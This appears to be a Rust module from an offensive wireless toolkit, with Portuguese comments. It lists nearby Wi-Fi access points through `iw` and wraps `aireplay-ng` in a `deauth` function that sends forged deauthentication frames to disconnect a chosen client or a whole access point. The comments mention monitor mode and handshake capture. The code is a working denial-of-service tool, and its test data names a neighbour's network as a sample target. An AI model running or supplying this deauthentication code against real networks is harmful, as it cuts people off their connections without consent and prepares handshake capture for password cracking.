//! Wi-Fi ofensivo: lista de APs (`iw dev <iface> scan`) e deauth (`aireplay-ng`).
//!
//! Deauth e captura de handshake exigem uma placa em modo monitor (ex.: `airmon-ng start
//! wlan0`) e privilégio. O frame de deauth é forjado pelo aireplay-ng; aqui só orquestramos.

use std::process::Stdio;

use serde::Serialize;
use tokio::process::Command;

/// Um ponto de acesso visto num scan.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize)]
pub struct Ap {
    pub bssid: String,
    pub ssid: String,
    pub channel: String,
    pub signal: String,
}

/// Lista os APs visíveis na interface (via `iw dev <iface> scan`).
pub async fn list_aps(iface: &str) -> Result<Vec<Ap>, String> {
    let output = Command::new("iw")
        .args(["dev", iface, "scan"])
        .env_clear()
        .env("LC_ALL", "C")
        .env("PATH", "/usr/bin:/bin:/usr/sbin:/sbin")
        .stdin(Stdio::null())
        .output()
        .await
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::NotFound {
                "iw não encontrado.".to_string()
            } else {
                format!("iw falhou: {e}")
            }
        })?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
    }
    Ok(parse_iw_scan(&String::from_utf8_lossy(&output.stdout)))
}

/// Envia frames de deauth (desconexão) contra um BSSID, via `aireplay-ng`.
/// Se `client` for informado, derruba só aquele cliente; senão, o AP inteiro.
pub async fn deauth(iface: &str, bssid: &str, count: u32, client: Option<&str>) -> Result<String, String> {
    let count = count.to_string();
    let mut args = vec!["-0", &count, "-a", bssid];
    if let Some(client) = client {
        args.extend(["-c", client]);
    }
    args.push(iface);

    let output = Command::new("aireplay-ng")
        .args(&args)
        .env_clear()
        .env("LC_ALL", "C")
        .env("PATH", "/usr/bin:/bin:/usr/sbin:/sbin")
        .stdin(Stdio::null())
        .output()
        .await
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::NotFound {
                "aireplay-ng não encontrado. Instale o aircrack-ng.".to_string()
            } else {
                format!("aireplay-ng falhou: {e}")
            }
        })?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
    }
    Ok(format!("{count} frames de deauth enviados a {bssid}"))
}

/// Separa a saída do `iw dev <iface> scan` em blocos por BSS.
fn parse_iw_scan(output: &str) -> Vec<Ap> {
    let mut aps = Vec::new();
    for block in output.split("BSS ").skip(1) {
        let bssid = block.split_whitespace().next().unwrap_or("").split('(').next().unwrap_or("").trim().to_string();
        if bssid.is_empty() {
            continue;
        }
        let field = |key: &str| {
            block.lines().find_map(|line| line.trim().strip_prefix(key).map(str::trim).map(str::to_string))
        };
        aps.push(Ap {
            bssid,
            ssid: field("SSID:").unwrap_or_default(),
            channel: block
                .lines()
                .find_map(|line| {
                    line.split("channel ").nth(1).map(|rest| rest.split_whitespace().next().unwrap_or("").to_string())
                })
                .unwrap_or_default(),
            signal: field("signal:").map(|s| s.split_whitespace().next().unwrap_or("").to_string()).unwrap_or_default(),
        });
    }
    aps
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_iw_scan() {
        let output = "BSS aa:bb:cc:dd:ee:ff(on wlan0)\n\
                      \tfreq: 2412\n\
                      \tDS Parameter set: channel 1\n\
                      \tsignal: -52.00 dBm\n\
                      \tSSID: minha-casa\n\
                      BSS 11:22:33:44:55:66(on wlan0)\n\
                      \tDS Parameter set: channel 11\n\
                      \tsignal: -71.00 dBm\n\
                      \tSSID: vizinho\n";
        let aps = parse_iw_scan(output);
        assert_eq!(aps.len(), 2);
        assert_eq!(aps[0].bssid, "aa:bb:cc:dd:ee:ff");
        assert_eq!(aps[0].ssid, "minha-casa");
        assert_eq!(aps[0].channel, "1");
        assert_eq!(aps[0].signal, "-52.00");
        assert_eq!(aps[1].ssid, "vizinho");
        assert_eq!(aps[1].channel, "11");
    }
}
